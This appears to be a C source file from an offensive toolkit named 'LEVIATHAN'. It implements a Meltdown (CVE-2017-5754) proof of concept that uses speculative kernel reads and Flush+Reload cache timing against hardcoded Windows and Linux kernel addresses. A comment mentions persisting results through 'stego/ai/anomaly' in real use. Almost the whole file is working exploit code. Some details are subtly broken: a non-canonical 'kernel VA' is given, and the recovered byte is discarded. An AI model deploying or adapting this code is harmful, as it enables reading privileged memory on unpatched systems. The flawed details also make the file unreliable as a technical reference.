/*
 * LEVIATHAN — MELTDOWN (CVE-2017-5754)
 * Speculative read of kernel-mapped memory leaks through cache timing.
 * The permission check faults, but the speculative read on the illegal
 * address still instantiates a cache line — letting us recover the byte
 * via Flush+Reload on the probe array.
 *
 * Mitigated by KPTI (kernel page table isolation). Works on pre-KPTI Intel.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_PROBE_SLOTS  256
#define LV_PAGE_SIZE    4096
#define LV_CACHE_HIT    80

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

static u32 probe_slot(u8 *slot) {
    u64 t1 = rdtsc_fenced();
    volatile u8 v = *slot;
    u64 t2 = rdtsc_fenced();
    (void)v;
    return (u32)(t2 - t1);
}

/* The raise_access SEH-wrap lets us survive the page fault and extract
 * the leaked byte via the probe array. */
static int g_kernel_read_faulted;

static void __declspec(noinline) do_kernel_read(u8 *kernel_addr, u8 *probe) {
    /* Stripped-down melt:
     *  1. mov al, [kernel_addr]  -- faults but speculatively completes
     *  2. shl rax, 12
     *  3. movzx rcx, byte ptr [probe + rax] -- caches the slot
     */
    __try {
        volatile u8 v = *(volatile u8 *)kernel_addr;
        volatile u8 t = probe[((u64)v) * LV_PAGE_SIZE];
        (void)v; (void)t;
    } __except (1) {
        g_kernel_read_faulted = 1;
    }
}

void spec_meltdown(void) {
    u8 *probe = (u8 *)VirtualAlloc(NULL, LV_PROBE_SLOTS * LV_PAGE_SIZE,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!probe) return;
    memset(probe, 0x00, LV_PROBE_SLOTS * LV_PAGE_SIZE);

    /* Try a range of kernel-space addresses on x86-64.
     * On Windows, canonical kernel VA is 0xFFFF080000000000+;
     * On Linux, 0xFFFF800000000000+.
     * The exception handler lets us survive even if the read faults. */
    static const uintptr_t k_targets[] = {
        0xFFFFF58000000000ULL,   /* Windows shared user data page alias */
        0xFFFF880000000000ULL,   /* Linux physmap       */
        0xFFFF810000000000ULL,   /* Linux vmalloc range  */
        0
    };

    for (u32 ti = 0; k_targets[ti]; ti++) {
        u8 *kaddr = (u8 *)k_targets[ti];

        for (u32 attempt = 0; attempt < 100; attempt++) {
            for (int i = 0; i < 256; i++) _mm_clflush(&probe[i * LV_PAGE_SIZE]);
            _mm_lfence();

            g_kernel_read_faulted = 0;
            do_kernel_read(kaddr, probe);

            _mm_lfence();

            for (int i = 0; i < 256; i++) {
                u32 dt = probe_slot(&probe[i * LV_PAGE_SIZE]);
                if (dt < LV_CACHE_HIT) {
                    /* Slot i cached before the fault: kernel byte == i */
                    /* Persist via stego/ai/anomaly in real usage */
                }
            }
            if (g_kernel_read_faulted) break;
        }
    }

    VirtualFree(probe, 0, MEM_RELEASE);
}
